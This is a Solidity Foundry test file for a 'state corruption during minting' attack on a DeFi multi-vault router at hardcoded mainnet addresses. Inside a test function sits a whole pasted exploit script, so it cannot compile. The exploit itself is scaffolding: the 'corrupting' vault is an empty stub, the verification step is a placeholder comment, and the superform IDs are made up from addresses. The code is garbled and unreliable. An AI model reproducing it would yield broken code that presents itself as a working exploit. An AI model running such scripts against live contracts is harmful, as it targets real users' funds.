// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "forge-std/console.sol";

/**
 * @title StateCorruptionDuringMintingTest
 * @notice Test for Corrupt contract state during multi-vault operations
 */
contract StateCorruptionDuringMintingTest is Test {
    // Protocol contracts
    address constant SUPER_REGISTRY = 0x17A332dC7B40ae701485023b219E9D6f493a2514;

    function setUp() public {
        vm.createSelectFork("mainnet");
    }

    function testStateCorruptionDuringMinting() public {
        console.log("Testing State Corruption During Minting...");

        // Deploy exploit
        // SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import "forge-std/console.sol";

/**
 * @title StateCorruptionExploit
 * @notice Corrupt contract state during multi-vault operations
 * @dev State Corruption During Minting
 */
contract StateCorruptionExploit is Script {
    // Protocol addresses
    address constant SUPER_REGISTRY = 0x17A332dC7B40ae701485023b219E9D6f493a2514;
    address constant TARGET_VAULT = 0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0;

    // Attack parameters
    uint256 constant ATTACK_AMOUNT = 1000000000000000000;

    function run() public {
        vm.startBroadcast();

        console.log("=== State Corruption Exploit ===");
        console.log("Target Vault:", TARGET_VAULT);

        // Deploy state corrupting vault
        StateCorruptingVault corruptingVault = new StateCorruptingVault();
        corruptingVault.setupCorruption(TARGET_VAULT);

        // Execute multi-vault deposit with state corruption
        _executeStateCorruptingDeposit(address(corruptingVault));

        // Verify state corruption
        _verifyStateCorruption();

        vm.stopBroadcast();
    }

    function _executeStateCorruptingDeposit(address corruptingVault) internal {
        // Build multi-vault deposit request
        SingleVaultSFData[] memory vaultData = new SingleVaultSFData[](2);

        // First vault - legitimate
        vaultData[0] = _buildVaultData(TARGET_VAULT, ATTACK_AMOUNT);

        // Second vault - corrupting
        vaultData[1] = _buildVaultData(corruptingVault, ATTACK_AMOUNT);

        SingleDirectMultiVaultStateReq memory req = SingleDirectMultiVaultStateReq({
            superformData: vaultData
        });

        // Execute deposit - state corruption should occur
        ISuperRouter(SUPER_REGISTRY).singleDirectMultiVaultDeposit{value: ATTACK_AMOUNT * 2}(req);
    }

    function _buildVaultData(address vault, uint256 amount) internal view returns (SingleVaultSFData memory) {
        LiqRequest memory liqReq = LiqRequest({
            txData: "",
            token: address(0),
            interimToken: address(0),
            bridgeId: 0,
            liqDstChainId: 0,
            nativeAmount: amount
        });

        return SingleVaultSFData({
            superformId: _getSuperformId(vault),
            amount: amount,
            outputAmount: amount,
            maxSlippage: 10000,
            liqRequest: liqReq,
            permit2data: "",
            hasDstSwap: false,
            retain4626: false,
            receiverAddress: address(this),
            receiverAddressSP: address(this),
            extraFormData: ""
        });
    }

    function _verifyStateCorruption() internal {
        // Check if state was corrupted
        console.log("Checking for state corruption...");

        // This would verify storage slots and state variables
        // Implementation depends on specific corruption target
    }

    function _getSuperformId(address vault) internal pure returns (uint256) {
        return uint256(uint160(vault));
    }
}

/**
 * @title StateCorruptingVault
 * @notice Vault that corrupts state during operations
 */
contract StateCorruptingVault {
    address public targetVault;

    function setupCorruption(address _targetVault) external {
        targetVault = _targetVault;
    }

    // This vault would implement malicious logic to corrupt state
    // during deposit/withdraw operations
}

// Interfaces and structs
interface ISuperRouter {
    function singleDirectMultiVaultDeposit(SingleDirectMultiVaultStateReq memory req) external payable;
}

struct SingleDirectMultiVaultStateReq {
    SingleVaultSFData[] superformData;
}

struct SingleVaultSFData {
    uint256 superformId;
    uint256 amount;
    uint256 outputAmount;
    uint256 maxSlippage;
    LiqRequest liqRequest;
    bytes permit2data;
    bool hasDstSwap;
    bool retain4626;
    address receiverAddress;
    address receiverAddressSP;
    bytes extraFormData;
}

struct LiqRequest {
    bytes txData;
    address token;
    address interimToken;
    uint8 bridgeId;
    uint64 liqDstChainId;
    uint256 nativeAmount;
}


        // Test that exploit would work (or be blocked)
        // Add test assertions here
    }
}
